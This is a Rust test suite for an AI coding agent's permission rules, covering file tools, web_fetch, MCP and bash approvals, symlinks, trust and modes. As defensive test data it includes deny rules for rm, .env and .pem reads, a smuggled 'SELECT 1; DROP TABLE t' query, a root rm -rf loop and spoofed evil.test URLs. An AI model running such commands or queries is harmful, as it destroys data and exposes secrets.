            // The other file tools have no rule here.
            assert_eq!(dir.decide(&p, "edit", path), NoRule, "{path}");
        }
        // A file that is not there yet, in a directory reached by a link.
        assert_eq!(dir.decide(&p, "read", "link/new.pem"), Deny);
        assert_eq!(dir.decide(&p, "write", "link/sub/new.pem"), Ask);
        assert_eq!(dir.decide(&p, "read", "other/new.pem"), NoRule);
        // The absolute path, and the rule written with one.
        let absolute = dir.0.join("link/key.pem").display().to_string();
        assert_eq!(dir.decide(&p, "read", &absolute), Deny);
        let rule = format!("read({}/real/**)", dir.0.display());
        let p = policy(&[], &[], &[&rule]);
        assert_eq!(dir.decide(&p, "read", "link/key.pem"), Deny);
        // A rule that spells the path through the link names the same
        // files: the directory, and the file the link `key` is.
        let p = policy(&[], &[], &["read(link/**)"]);
        assert_eq!(dir.decide(&p, "read", "real/key.pem"), Deny);
        assert_eq!(dir.decide(&p, "read", "link/key.pem"), Deny);
        assert_eq!(dir.decide(&p, "read", "key"), Deny);
        let p = policy(&[], &[], &["read(./key)"]);
        assert_eq!(dir.decide(&p, "read", "real/key.pem"), Deny);
        assert_eq!(dir.decide(&p, "read", "link/key.pem"), Deny);
        // The refusal names the rule as it is written.
        let verdict = p.decide("read", &json!({"path": "link/key.pem"}), &dir.0);
        assert_eq!(verdict.by.unwrap().rule, "read(./key)");
        // A bare name is a name in any directory, and names no file but
        // those called so: the link, not what it leads to by its own name.
        let p = policy(&[], &[], &["read(key)"]);
        assert_eq!(dir.decide(&p, "read", "key"), Deny);
        assert_eq!(dir.decide(&p, "read", "real/key.pem"), NoRule);
    }

    /// An allow rule lets through what it spells and no more: where a link
    /// leads is not what the user allowed, and is not allowed for it.
    #[cfg(unix)]
    #[test]
    fn an_allow_rule_is_not_widened_by_a_symlink() {
        let dir = Linked::new("allow");
        let p = policy(&["write(real/**)", "grep(real/**)"], &[], &[]);
        assert_eq!(dir.decide(&p, "write", "real/key.pem"), Allow);
        assert_eq!(dir.decide(&p, "write", "link/key.pem"), NoRule);
        assert_eq!(dir.decide(&p, "write", "key"), NoRule);
        assert_eq!(dir.decide(&p, "grep", "real"), Allow);
        assert_eq!(dir.decide(&p, "grep", "link"), NoRule);
        let p = policy(&["write(link/**)"], &[], &[]);
        assert_eq!(dir.decide(&p, "write", "link/key.pem"), Allow);
        assert_eq!(dir.decide(&p, "write", "real/key.pem"), NoRule);
        // And a deny rule holds over an allow rule that spells the path
        // another way.
        let p = policy(&["read(link/**)"], &[], &["read(real/**)"]);
        assert_eq!(dir.decide(&p, "read", "link/key.pem"), Deny);
    }

    /// A search started through a link comes to paths the rules do not
    /// spell: a rule that names the directory the link leads to refuses
    /// the search, and one that names files below it has them left out.
    #[cfg(unix)]
    #[test]
    fn a_search_through_a_symlink_is_held_to_where_it_leads() {
        let dir = Linked::new("search");
        std::fs::write(dir.0.join("real/notes.txt"), "x").unwrap();
        let grep = |p: &Policy, path: &str, runs: Runs| {
            p.decide_as("grep", &json!({"pattern": "x", "path": path}), &dir.0, runs)
        };
        // The directory itself: refused, by either name.
        let p = policy(&[], &[], &["read(real)"]);
        for start in ["real", "link"] {
            assert_eq!(grep(&p, start, Runs::Here).decision, Deny, "{start}");
        }
        // Files below it: the search runs and leaves them out, by either
        // name — and is refused where nothing would leave them out.
        let p = policy(&[], &[], &["read(real/*.pem)", "grep(real/*.pem)"]);
        for start in ["real", "link"] {
            assert_eq!(grep(&p, start, Runs::Here).decision, NoRule, "{start}");
            assert_eq!(grep(&p, start, Runs::Elsewhere).decision, Deny, "{start}");
            let args = json!({"pattern": "x", "path": start});
            let screen = p.screen("grep", &args, &dir.0, Mode::AutoEdit).unwrap();
            assert!(screen.hides(&dir.0.join(start).join("key.pem")), "{start}");
            assert!(
                !screen.hides(&dir.0.join(start).join("notes.txt")),
                "{start}"
            );
            // The process of a subagent is handed the same screen.
            let wired = screen::Screen::from_wire(&screen.wire()).unwrap();
            assert!(wired.hides(&dir.0.join(start).join("key.pem")), "{start}");
            assert!(
                !wired.hides(&dir.0.join(start).join("notes.txt")),
                "{start}"
            );
        }
        // An ask rule of `read` that names where the link leads asks, and
        // the yes covers the directory.
        let p = policy(&[], &["read(real)"], &[]);
        assert_eq!(grep(&p, "link", Runs::Here).decision, Ask);
        let args = json!({"pattern": "x", "path": "link"});
        assert!(p.screen("grep", &args, &dir.0, Mode::AutoEdit).is_none());
    }

    #[test]
    fn a_pattern_written_for_the_json_arguments_still_matches_them() {
        let p = policy(
            &["glob(*\"pattern\":\"*.md\"*)"],
            &[],
            &["grep(*\"path\":\"vendor*)"],
        );
        assert!(p.problems.is_empty(), "{:?}", p.problems);
        let root = Path::new(ROOT);
        let d = |tool: &str, args: Value| p.decide(tool, &args, root).decision;
        assert_eq!(d("grep", json!({"pattern": "x", "path": "vendor/a"})), Deny);
        assert_eq!(d("grep", json!({"pattern": "x", "path": "src"})), NoRule);
        assert_eq!(d("grep", json!({"pattern": "x"})), NoRule);
        assert_eq!(d("glob", json!({"pattern": "*.md"})), Allow);
        assert_eq!(d("glob", json!({"pattern": "*.rs"})), NoRule);
        // One that is neither is reported, like a file tool's.
        assert!(Rule::parse("grep([)").is_err());
        assert!(Rule::parse("tree(src/{a,b)").is_err());
    }

    #[test]
    fn always_for_a_directory_tool_names_where_it_started() {
        let p = policy(&[], &[], &[]);
        let root = Path::new(ROOT);
        let args = json!({"pattern": "x", "path": "/srv/logs"});
        let rules = p.propose("grep", &args, root);
        assert_eq!(rules, ["grep(/srv/logs)"]);
        let saved = p.with_allow(&rules).unwrap();
        assert_eq!(saved.decide("grep", &args, root).decision, Allow);
        let below = json!({"pattern": "x", "path": "/srv/logs/2024"});
        assert_eq!(saved.decide("grep", &below, root).decision, Allow);
        assert_eq!(saved.decide("grep", &json!({}), root).decision, NoRule);
        assert_eq!(p.propose("ls", &json!({}), root), ["ls(/work/proj)"]);
    }

    // ── web_fetch and other tools ───────────────────────────────────────

    #[test]
    fn url_hosts() {
        let host = |u: &str| url_host(u);
        assert_eq!(
            host("https://Example.com/a?b#c").as_deref(),
            Some("example.com")
        );
        assert_eq!(
            host("http://example.com:8080").as_deref(),
            Some("example.com")
        );
        assert_eq!(host("https://example.com.").as_deref(), Some("example.com"));
        assert_eq!(host("https://[::1]:80/x").as_deref(), Some("::1"));
        // Userinfo is not the host.
        assert_eq!(
            host("https://example.com@evil.test/").as_deref(),
            Some("evil.test")
        );
        assert_eq!(
            host("https://example.com:pw@evil.test:443/").as_deref(),
            Some("evil.test")
        );
        assert_eq!(
            host("https://evil.test/?u=https://example.com/").as_deref(),
            Some("evil.test")
        );
        assert_eq!(
            host("https://evil.test#@example.com").as_deref(),
            Some("evil.test")
        );
        // Not readable with certainty.
        assert_eq!(host("https://evil.test\\@example.com/"), None);
        assert_eq!(host("example.com/path"), None);
        assert_eq!(host("https:///path"), None);
        assert_eq!(host("https://exa mple.com/"), None);
    }

    #[test]
    fn web_fetch_domain_rules() {
        let p = policy(
            &[
                "web_fetch(domain:example.com)",
                "web_fetch(https://docs.rs/*)",
            ],
            &[],
            &[
                "web_fetch(domain:internal.example.com)",
                "web_fetch(domain:*.corp)",
            ],
        );
        assert_eq!(fetch(&p, "https://example.com/x"), Allow);
        assert_eq!(fetch(&p, "https://api.example.com/x"), Allow);
        assert_eq!(fetch(&p, "https://EXAMPLE.com/x"), Allow);
        assert_eq!(fetch(&p, "https://docs.rs/serde"), Allow);
        assert_eq!(fetch(&p, "https://internal.example.com/x"), Deny);
        assert_eq!(fetch(&p, "https://a.internal.example.com/x"), Deny);
        assert_eq!(fetch(&p, "https://wiki.corp/x"), Deny);
        for url in [
            "https://notexample.com/",
            "https://example.com.evil.test/",
            "https://example.com@evil.test/",
            "https://evil.test/example.com",
            "https://evil.test/?https://docs.rs/",
            "https://docs.rs.evil.test/",
            "http://docs.rs/serde",
            "not a url",
        ] {
            assert_eq!(fetch(&p, url), NoRule, "{url}");
        }
    }

    #[test]
    fn other_tools_match_on_tool_name_and_json() {
        let p = policy(
            &["mcp__github__*", "mcp__db__query(*\"sql\":\"SELECT *)"],
            &[],
            &["mcp__github__delete_*", "mcp__*__query(*DROP *)"],
        );
        let root = Path::new(ROOT);
        let d = |tool: &str, args: Value| p.decide(tool, &args, root).decision;
        assert_eq!(d("mcp__github__list_issues", json!({})), Allow);
        assert_eq!(d("mcp__github__delete_repo", json!({})), Deny);
        assert_eq!(d("mcp__gitlab__list", json!({})), NoRule);
        assert_eq!(d("mcp__db__query", json!({"sql": "SELECT 1"})), Allow);
        assert_eq!(d("mcp__db__query", json!({"sql": "UPDATE t"})), NoRule);
        assert_eq!(
            d("mcp__db__query", json!({"sql": "SELECT 1; DROP TABLE t"})),
            Deny
        );
        assert_eq!(d("mcp__other__query", json!({"q": "DROP x"})), Deny);
    }

    // ── "always" ────────────────────────────────────────────────────────

    fn proposed(command: &str) -> Vec<String> {
        policy(&[], &[], &[]).propose("bash", &json!({ "command": command }), Path::new(ROOT))
    }

    #[test]
    fn always_proposes_a_narrow_bash_rule() {
        assert_eq!(proposed("cargo test --lib foo"), ["bash(cargo test *)"]);
        assert_eq!(proposed("git status"), ["bash(git status)"]);
        assert_eq!(proposed("git"), ["bash(git)"]);
        assert_eq!(proposed("ls -la src"), ["bash(ls *)"]);
        assert_eq!(proposed("ls"), ["bash(ls)"]);
        assert_eq!(proposed("./run.sh --fast"), ["bash(./run.sh *)"]);
        assert_eq!(proposed("time cargo build"), ["bash(cargo build)"]);
        assert_eq!(
            proposed("python manage.py test"),
            ["bash(python manage.py *)"]
        );
        assert_eq!(
            proposed("RUST_BACKTRACE=1 cargo test x"),
            ["bash(RUST_BACKTRACE=1 cargo test *)"]
        );
        assert_eq!(
            proposed("cargo test 2>&1 | tail -5"),
            ["bash(cargo test)", "bash(tail *)"]
        );
        assert_eq!(
            proposed("cd sub && make -j4 && make test"),
            ["bash(cd *)", "bash(make *)"]
        );
        assert_eq!(proposed("sh -c 'cargo fmt --check'"), ["bash(cargo fmt *)"]);
        // Destructive programs: the exact command only.
        assert_eq!(proposed("rm -rf target"), ["bash(rm -rf target)"]);
        assert_eq!(proposed("chmod +x run.sh"), ["bash(chmod +x run.sh)"]);
    }

    #[test]
    fn always_proposes_nothing_for_open_ended_commands() {
        for cmd in [
            "sh script.sh",
            "bash",
            "bash -c \"$X\"",
            "env FOO=1 make",
            "xargs rm",
            "sudo make install",
            "eval ls",
            "python -c 'print(1)'",
            "python3 -m http.server",
            "python",
            "node -e '1'",
            "find . -name x -exec rm {} +",
            "git -C /elsewhere push",
            "ssh host ls",
            "$CMD x",
            "ls | sh",
            "ls > out",
            "ls 'unbalanced",
            "if true; then ls; fi",
            "rm *",
            "'my prog' x",
            "",
        ] {
            assert!(proposed(cmd).is_empty(), "{cmd:?}: {:?}", proposed(cmd));
        }
    }

    #[test]
    fn always_skips_parts_already_allowed() {
        let p = policy(&["bash(cargo *)"], &[], &[]);
        let rules = p.propose(
            "bash",
            &json!({ "command": "cargo build && ls target" }),
            Path::new(ROOT),
        );
        assert_eq!(rules, ["bash(ls *)"]);
    }

    #[test]
    fn always_for_other_tools() {
        let p = policy(&[], &[], &[]);
        let root = Path::new(ROOT);
        assert_eq!(
            p.propose("mcp__github__create_issue", &json!({"title": "x"}), root),
            ["mcp__github__create_issue"]
        );
        assert_eq!(p.propose("node", &json!({"network": true}), root), ["node"]);
        assert!(
            p.propose("node", &json!({"allow_read": ["/etc"]}), root)
                .is_empty()
        );
        assert_eq!(
            p.propose("web_fetch", &json!({"url": "https://Docs.rs/serde"}), root),
            ["web_fetch(domain:docs.rs)"]
        );
        assert!(
            p.propose("web_fetch", &json!({"url": "nope"}), root)
                .is_empty()
        );
        assert_eq!(
            p.propose("read", &json!({"path": "/tmp/shot[1].png"}), root),
            ["read(/tmp/shot[[]1[]].png)"]
        );
    }

    /// A [`Ui`] that answers every prompt the same way and records the rest.
    struct Scripted {
        answer: fn() -> Approval,
        asked: usize,
        infos: Vec<String>,
        /// Nobody can be asked here (a headless run).
        absent: bool,
        /// Somebody can be asked, and does not answer (a client that times
        /// out): the refusal from `answer` is nobody's.
        unanswered: bool,
        /// The approval reviewer's verdicts, as shown.
        reviews: Vec<String>,
    }

    impl Scripted {
        fn new(answer: fn() -> Approval) -> Self {
            Self {
                answer,
                asked: 0,
                infos: Vec::new(),
                absent: false,
                unanswered: false,
                reviews: Vec::new(),
            }
        }
    }

    impl Ui for Scripted {
        fn reasoning(&mut self, _: &str) {}
        fn content(&mut self, _: &str) {}
        fn tool_start(&mut self, _: &str, _: &str) {}
        fn tool_end(&mut self, _: &str, _: &str, _: bool) {}
        fn info(&mut self, text: &str) {
            self.infos.push(text.to_string());
        }
        fn ask_approval(&mut self, _: &str, _: &str) -> Approval {
            self.asked += 1;
            (self.answer)()
        }
        fn unattended(&mut self) -> bool {
            self.absent || (self.unanswered && self.asked > 0)
        }
        fn approval_reviewed(&mut self, review: &reviewer::Record) {
            self.reviews.push(review.line());
        }
        fn notice(&mut self, _: &str) {}
    }

    /// Whether a call can modify something, as the session would know it:
    /// the built-in tool's own answer, and yes for anything else.
    fn modifies(tool: &str, args: &Value) -> bool {
        tools::builtin_registry()
            .get(tool)
            .is_none_or(|t| t.mutates(args))
    }

    /// Run one call through [`approve_with`] in a scratch project.
    struct Gate {
        dir: PathBuf,
        settings: Settings,
        mode: Mode,
        /// The project's standing; trusted unless a test says otherwise.
        trust: Trust,
    }

    impl Gate {
        fn new(name: &str, permissions: Permissions) -> Self {
            let dir =
                crate::testdir::root().join(format!("atelier-perm-{name}-{}", std::process::id()));
            std::fs::create_dir_all(&dir).unwrap();
            Self {
                trust: crate::trust::testing::open(&dir),
                dir,
                settings: Settings {
                    permissions,
                    ..Settings::default()
                },
                mode: Mode::AutoEdit,
            }
        }

        fn call(
            &mut self,
            tool: &str,
            args: Value,
            needs_approval: bool,
            ui: &mut Scripted,
        ) -> Result<(), String> {
            self.judged(
                tool,
                args,
                (!needs_approval).then_some(false),
                None,
                None,
                ui,
            )
        }

        /// A call with everything that can answer in the user's place: a
        /// `pre_tool` hook's word on it (`Some(true)`: approved; `None`:
        /// none, and the tool asks by default; `Some(false)`: none, and it
        /// does not), `permission_request` hooks, and the approval
        /// reviewer's model.
        fn judged(
            &mut self,
            tool: &str,
            args: Value,
            pre_tool: Option<bool>,
            hooks: Option<&crate::hooks::Hooks>,
            judge: Option<&mut Judge>,
            ui: &mut Scripted,
        ) -> Result<(), String> {
            // As `approve` builds it: the project's rules as they apply.
            let policy = Policy::new(
                &self.trust.permissions(&self.settings.permissions),
                &Permissions::default(),
                Some(PathBuf::from(HOME)),
            );
            let arguments = args.to_string();
            let req = Request {
                tool,
                arguments: &arguments,
                needs_approval: pre_tool != Some(false),
                hook_allowed: pre_tool == Some(true),
                hooks,
                mutates: modifies(tool, &args),
            };
            let (dir, mode, trust) = (&self.dir, self.mode, &self.trust);
            let settings = &mut self.settings;
            match judge {
                Some(judge) => {
                    let mut host = reviewer::Host {
                        call: &mut |_| judge.answer(),
                        context: &reviewer::Context::default,
                        preflight: false,
                    };
                    let host = Some(&mut host);
                    approve_with(&policy, settings, dir, mode, req, trust, host, ui)
                }
                None => approve_with(&policy, settings, dir, mode, req, trust, None, ui),
            }
        }

        /// A `bash` call with the reviewer's model at hand.
        fn judged_bash(
            &mut self,
            command: &str,
            judge: &mut Judge,
            ui: &mut Scripted,
        ) -> Result<(), String> {
            let args = json!({ "command": command });
            self.judged("bash", args, None, None, Some(judge), ui)
        }

        fn bash(&mut self, command: &str, ui: &mut Scripted) -> Result<(), String> {
            self.call("bash", json!({ "command": command }), true, ui)
        }

        /// A call of a tool that runs unasked, decided as for a session
        /// that then runs it itself: under the screen of its rules.
        fn own(&mut self, tool: &str, args: Value, ui: &mut Scripted) -> Result<(), String> {
            let policy = Policy::new(
                &self.trust.permissions(&self.settings.permissions),
                &Permissions::default(),
                Some(PathBuf::from(HOME)),
            );
            let arguments = args.to_string();
            let req = Request {
                tool,
                arguments: &arguments,
                needs_approval: false,
                hook_allowed: false,
                hooks: None,
                mutates: modifies(tool, &args),
            };
            let (dir, mode, trust) = (&self.dir, self.mode, &self.trust);
            let settings = &mut self.settings;
            approve_under(
                &policy,
                settings,
                dir,
                mode,
                req,
                trust,
                None,
                ui,
                Runs::Here,
            )
        }
    }

    impl Drop for Gate {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    #[test]
    fn deny_refuses_without_asking_and_names_the_rule() {
        let mut gate = Gate::new("deny", perms(&["bash"], &[], &["bash(rm *)"]));
        let mut ui = Scripted::new(|| Approval::Once);
        let err = gate.bash("ls; rm -rf x", &mut ui).unwrap_err();
        assert!(err.contains("`bash(rm *)`"), "{err}");
        assert_eq!(ui.asked, 0);
        // …even with every prompt auto-approved.
        gate.mode = Mode::Yolo;
        assert!(gate.bash("rm x", &mut ui).is_err());
        assert!(gate.bash("ls", &mut ui).is_ok());
        assert_eq!(ui.asked, 0);
    }

    #[test]
    fn a_search_is_refused_whole_only_for_somebody_else_to_run() {
        let rules = perms(&[], &["tree(docs/**)"], &["grep(*.pem)", "read(.env*)"]);
        let mut gate = Gate::new("screened", rules);
        let mut ui = Scripted::new(|| Approval::Once);
        let search = json!({"pattern": "x"});
        // Decided for a call that runs elsewhere (a subagent's, a CLI
        // backend's own tool): refused for what it would come to.
        let err = gate
            .call("grep", search.clone(), false, &mut ui)
            .unwrap_err();
        assert!(
            err.contains("`grep` from `.` would reach paths the rule names"),
            "{err}"
        );
        // Decided for the session that runs it: it runs, and the screen
        // leaves the paths out. In every mode that runs a search.
        for mode in [Mode::Plan, Mode::AskEdits, Mode::AutoEdit, Mode::Yolo] {
            gate.mode = mode;
            assert_eq!(gate.own("grep", search.clone(), &mut ui), Ok(()), "{mode}");
        }
        gate.mode = Mode::AutoEdit;
        // Pointed at what a rule names — `grep`'s or `read`'s — it is
        // refused, and nobody is asked.
        for path in ["certs/a.pem", ".env"] {
            let at = json!({"pattern": "x", "path": path});
            let err = gate.own("grep", at, &mut ui).unwrap_err();
            assert!(
                err.starts_with("error: refused by the permission rule"),
                "{err}"
            );
        }
        assert_eq!(ui.asked, 0);
        // An ask rule asks once for the call, and says what a yes covers.
        assert_eq!(gate.own("tree", json!({}), &mut ui), Ok(()));
        assert_eq!(ui.asked, 1);
        assert_eq!(
            ui.infos,
            [
                "the rule `tree(docs/**)` asks before this runs",
                "`tree` from `.` would reach paths the rule names: approving the call lets it \
                 read them",
            ]
        );
    }

    #[test]
    fn ask_rule_prompts_for_a_tool_that_would_not() {
        let mut gate = Gate::new("ask", perms(&[], &["read(.env*)"], &[]));
        let mut ui = Scripted::new(|| Approval::Deny);
        // `read` inside the project needs no approval by default…
        assert!(
            gate.call("read", json!({"path": "src/a.rs"}), false, &mut ui)
                .is_ok()
        );
        assert_eq!(ui.asked, 0);
        // …but the ask rule prompts, and the user's no is final.
        let err = gate
            .call("read", json!({"path": ".env"}), false, &mut ui)
            .unwrap_err();
        assert_eq!(err, DENIED);
        assert_eq!(ui.asked, 1);
        assert!(ui.infos.iter().any(|i| i.contains("read(.env*)")));
        // Auto-approve answers the prompt.
        gate.mode = Mode::Yolo;
        assert!(
            gate.call("read", json!({"path": ".env"}), false, &mut ui)
                .is_ok()
        );
        assert_eq!(ui.asked, 1);
    }

    #[test]
    fn always_on_an_ask_rule_saves_nothing() {
        let mut gate = Gate::new("ask-always", perms(&[], &["bash(git push *)"], &[]));
        let mut ui = Scripted::new(|| Approval::Always);
        assert!(gate.bash("git push", &mut ui).is_ok());
        assert!(gate.settings.permissions.allow.is_empty());
        assert!(gate.bash("git push", &mut ui).is_ok());
        assert_eq!(ui.asked, 2);
    }

    /// An untrusted project's allow rules approve nothing; its deny and ask
    /// rules still bind; and "always" works for the session without
    /// vouching for the rest of the file.
    #[test]
    fn an_untrusted_projects_allow_rules_do_not_count() {
        let rules = perms(&["bash"], &["bash(git push *)"], &["bash(rm *)"]);
        let mut gate = Gate::new("untrusted", rules);
        gate.trust = crate::trust::testing::closed(&gate.dir);
        let mut ui = Scripted::new(|| Approval::Deny);
        // `allow = ["bash"]` would have run this unasked.
        assert_eq!(gate.bash("make", &mut ui).unwrap_err(), DENIED);
        assert_eq!(ui.asked, 1);
        assert!(
            gate.bash("rm -rf x", &mut ui)
                .unwrap_err()
                .contains("`bash(rm *)`")
        );
        assert_eq!(gate.bash("git push origin", &mut ui).unwrap_err(), DENIED);
        assert_eq!(ui.asked, 2);

        let mut ui = Scripted::new(|| Approval::Always);
        assert!(gate.bash("cargo test --lib", &mut ui).is_ok());
        assert!(
            ui.infos.iter().any(|i| i.contains("not trusted")),
            "{:?}",
            ui.infos
        );
        // Saved next to what was there, in force now, and the project is
        // no more trusted than before.
        assert_eq!(
            gate.settings.permissions.allow,
            ["bash", "bash(cargo test *)"]
        );
        assert!(gate.bash("cargo test other", &mut ui).is_ok());
        assert_eq!(ui.asked, 1);
        assert!(!gate.trust.active());
        let mut ui = Scripted::new(|| Approval::Deny);
        assert_eq!(gate.bash("make", &mut ui).unwrap_err(), DENIED);

        // A rule the file already holds is still the user's to give.
        let mut gate = Gate::new("untrusted-held", perms(&["bash(cargo test *)"], &[], &[]));
        gate.trust = crate::trust::testing::closed(&gate.dir);
        let mut ui = Scripted::new(|| Approval::Always);
        assert!(gate.bash("cargo test --lib", &mut ui).is_ok());
        assert!(gate.bash("cargo test again", &mut ui).is_ok());
        assert_eq!(ui.asked, 1);
        assert_eq!(gate.settings.permissions.allow, ["bash(cargo test *)"]);
    }

    #[test]
    fn always_saves_a_narrow_rule_and_stops_asking() {
        let mut gate = Gate::new("always", Permissions::default());
        let mut ui = Scripted::new(|| Approval::Always);
        assert!(gate.bash("cargo test --lib", &mut ui).is_ok());
        assert_eq!(gate.settings.permissions.allow, ["bash(cargo test *)"]);
        assert!(
            ui.infos.iter().any(|i| i.contains("`bash(cargo test *)`")),
            "{:?}",
            ui.infos
        );
        // Persisted, and reloads as written.
        let saved = Settings::load(&gate.dir).unwrap();
        assert_eq!(saved.permissions.allow, ["bash(cargo test *)"]);
        assert!(saved.permissions.deny.is_empty());
        // The same kind of call no longer asks; a different one does.
        assert!(gate.bash("cargo test other", &mut ui).is_ok());
        assert_eq!(ui.asked, 1);
        assert!(gate.bash("cargo test; cargo publish", &mut ui).is_ok());
        assert_eq!(ui.asked, 2);
        assert_eq!(
            gate.settings.permissions.allow,
            ["bash(cargo test *)", "bash(cargo publish)"]
        );
    }

    #[test]
    fn always_on_a_launcher_is_once() {
        let mut gate = Gate::new("launcher", Permissions::default());
        let mut ui = Scripted::new(|| Approval::Always);
        for cmd in [
            "sh -c \"$X\"",
            "sudo make install",
            "python -c 'x'",
            "ls > out",
            "(ls)",
        ] {
            assert!(gate.bash(cmd, &mut ui).is_ok(), "{cmd}");
            assert!(gate.bash(cmd, &mut ui).is_ok(), "{cmd}");
        }
        assert_eq!(ui.asked, 10);
        assert!(gate.settings.permissions.allow.is_empty());
        assert!(ui.infos.iter().any(|i| i.contains("allowed once")));
        assert!(!Settings::path(&gate.dir).exists());
    }

    #[test]
    fn always_on_an_mcp_tool_saves_its_name() {
        let mut gate = Gate::new("mcp", Permissions::default());
        let mut ui = Scripted::new(|| Approval::Always);
        assert!(
            gate.call("mcp__gh__list", json!({"a": 1}), true, &mut ui)
                .is_ok()
        );
        assert_eq!(gate.settings.permissions.allow, ["mcp__gh__list"]);
        assert!(
            gate.call("mcp__gh__list", json!({"a": 2}), true, &mut ui)
                .is_ok()
        );
        assert_eq!(ui.asked, 1);
        assert!(
            gate.call("mcp__gh__delete", json!({}), true, &mut ui)
                .is_ok()
        );
        assert_eq!(ui.asked, 2);
    }

    /// A `pre_tool` hook's approval spares the user the prompt, also past
    /// an ask rule, but never overrides a deny rule.
    #[test]
    fn a_hooks_approval_does_not_override_deny() {
        let mut gate = Gate::new("hookallow", Permissions::default());
        let mut ui = Scripted::new(|| Approval::Deny);
        let policy = policy(&[], &["bash(make *)"], &["bash(rm *)"]);
        let mut call = |command: &str, ui: &mut Scripted| {
            let arguments = json!({ "command": command }).to_string();
            let req = Request {
                tool: "bash",
                arguments: &arguments,
                needs_approval: true,
                hook_allowed: true,
                hooks: None,
                mutates: true,
            };
            approve_with(
                &policy,
                &mut gate.settings,
                &gate.dir,
                Mode::AutoEdit,
                req,
                &gate.trust,
                None,
                ui,
            )
        };
        assert!(call("cargo build", &mut ui).is_ok());
        assert!(call("make all", &mut ui).is_ok());
        assert!(
            call("rm -rf x", &mut ui)
                .unwrap_err()
                .contains("permission rule")
        );
        assert_eq!(ui.asked, 0);
    }

    /// With the pre-flight on, a complex command's prompt gets the model's
    /// summary after the rule-based signals; a simple one, a failed
    /// request, or nobody at the prompt gets none — and the prompt comes
    /// either way.
    #[test]
    fn a_complex_command_is_summarized_before_its_prompt() {
        let gate = Gate::new("preflight", Permissions::default());
        let policy = policy(&[], &[], &[]);
        let run = |command: &str, reply: Result<&str, reviewer::Failure>, ui: &mut Scripted| {
            let arguments = json!({ "command": command }).to_string();
            let req = Request {
                tool: "bash",
                arguments: &arguments,
                needs_approval: true,
                hook_allowed: false,
                hooks: None,
                mutates: true,
            };
            let mut asked = 0;
            let mut call = |_: &reviewer::Query| {
                asked += 1;
                reply.clone().map(|text| reviewer::Reply {
                    text: text.to_string(),
                    model: "test/summarizer".to_string(),
                })
            };
            let mut host = reviewer::Host {
                call: &mut call,
                context: &reviewer::Context::default,
                preflight: true,
            };
            let mut settings = gate.settings.clone();
            let (dir, trust) = (&gate.dir, &gate.trust);
            let result = approve_with(
                &policy,
                &mut settings,
                dir,
                Mode::AutoEdit,
                req,
                trust,
                Some(&mut host),
                ui,
            );
            (result, asked)
        };
        let script = "for f in /tmp/x/*; do sudo rm -rf \"$f\"; done";

        let mut ui = Scripted::new(|| Approval::Once);
        let (result, asked) = run(script, Ok("Deletes everything in /tmp/x as root."), &mut ui);
        assert!(result.is_ok());
        assert_eq!((asked, ui.asked), (1, 1));
        let summary = ui.infos.last().unwrap();
        assert!(
            summary.contains("advisory: Deletes everything"),
            "{summary}"
        );
        // The rule-based signals are still there, ahead of it.
        assert!(ui.infos[0].starts_with("⚠"), "{:?}", ui.infos);
        // Saying it is waiting, before the request.
        assert!(
            ui.infos[ui.infos.len() - 2].starts_with("🔎 pre-flight: asking"),
            "{:?}",
            ui.infos
        );

        let mut ui = Scripted::new(|| Approval::Once);
        let (_, asked) = run("cargo test", Ok("Runs the tests."), &mut ui);
        assert_eq!((asked, ui.asked), (0, 1));
        assert!(ui.infos.is_empty(), "{:?}", ui.infos);

        let mut ui = Scripted::new(|| Approval::Once);
        let failed = Err(reviewer::Failure::Failed("timed out".into()));
        let (result, asked) = run(script, failed, &mut ui);
        assert!(result.is_ok());
        assert_eq!((asked, ui.asked), (1, 1));
        // Only the signals and the note that it asked: no summary.
        assert!(
            ui.infos
                .iter()
                .all(|i| i.starts_with("⚠") || i.starts_with("🔎 pre-flight: asking")),
            "{:?}",
            ui.infos
        );

        let mut ui = Scripted::new(|| Approval::Deny);
        ui.absent = true;
        let (result, asked) = run(script, Ok("Deletes."), &mut ui);
        assert_eq!(result.unwrap_err(), DENIED);
        assert_eq!(asked, 0);
    }

    #[test]
    fn defaults_apply_when_no_rule_matches() {
        let mut gate = Gate::new("default", perms(&["bash(ls *)"], &[], &[]));
        let mut ui = Scripted::new(|| Approval::Deny);
        assert!(gate.bash("ls -la", &mut ui).is_ok());
        assert_eq!(gate.bash("make", &mut ui).unwrap_err(), DENIED);
        assert_eq!(ui.asked, 1);
        // Malformed arguments are judged as no arguments.
        let req = Request {
            tool: "bash",
            arguments: "{not json",
            needs_approval: true,
            hook_allowed: false,
            hooks: None,
            mutates: true,
        };
        let policy = policy(&["bash(ls *)"], &[], &[]);
        let (dir, mode, trust) = (&gate.dir, Mode::AutoEdit, &gate.trust);
        let refused = approve_with(
            &policy,
            &mut gate.settings,
            dir,
            mode,
            req,
            trust,
            None,
            &mut ui,
        );
        assert!(refused.is_err());
        assert_eq!(ui.asked, 2);
    }

    // ── modes ───────────────────────────────────────────────────────────

    #[test]
    fn mode_names_round_trip_and_typos_are_errors() {
        for mode in Mode::ALL {
            assert_eq!(Mode::parse(mode.name()), Ok(mode));
            assert_eq!(mode.to_string(), mode.name());
        }
        assert_eq!(Mode::parse(" plan "), Ok(Mode::Plan));
        assert_eq!(Mode::default(), Mode::AutoEdit);
        for bad in ["", "pln", "Plan", "default", "auto", "auto_edit"] {
            let err = Mode::parse(bad).unwrap_err();
            assert!(
                err.contains("plan, delegate, ask-edits, auto-edit, yolo"),
                "{err}"
            );
        }
    }

    #[test]
    fn mode_in_settings_is_kebab_case() {
        let settings: Settings =
            tomlproc::serde::from_str("[defaults]\nmode = \"ask-edits\"\n").unwrap();
        assert_eq!(settings.defaults.mode, Some(Mode::AskEdits));
        assert!(tomlproc::serde::from_str::<Settings>("[defaults]\nmode = \"pln\"\n").is_err());
        // Unset stays out of the file.
        let text = tomlproc::serde::to_string_pretty(&Settings::default()).unwrap();
        assert!(!text.contains("mode"), "{text}");
    }

    #[test]
    fn starting_mode_from_approve_and_defaults() {
        let defaults = |mode, approve| Defaults {
            mode,
            approve,
            ..Defaults::default()
        };
        // Nothing set: today's behaviour.
        assert_eq!(Mode::resolve(None, &defaults(None, None)), Mode::AutoEdit);
        // ATELIER_APPROVE=all is yolo, over anything in the file.
        for v in ["all", "yes", "1"] {
            let d = defaults(Some(Mode::Plan), Some(false));
            assert_eq!(Mode::resolve(Some(v), &d), Mode::Yolo);
        }
        // `[defaults] approve = true` is yolo, unless the env says otherwise…
        let approve = defaults(None, Some(true));
        assert_eq!(Mode::resolve(None, &approve), Mode::Yolo);
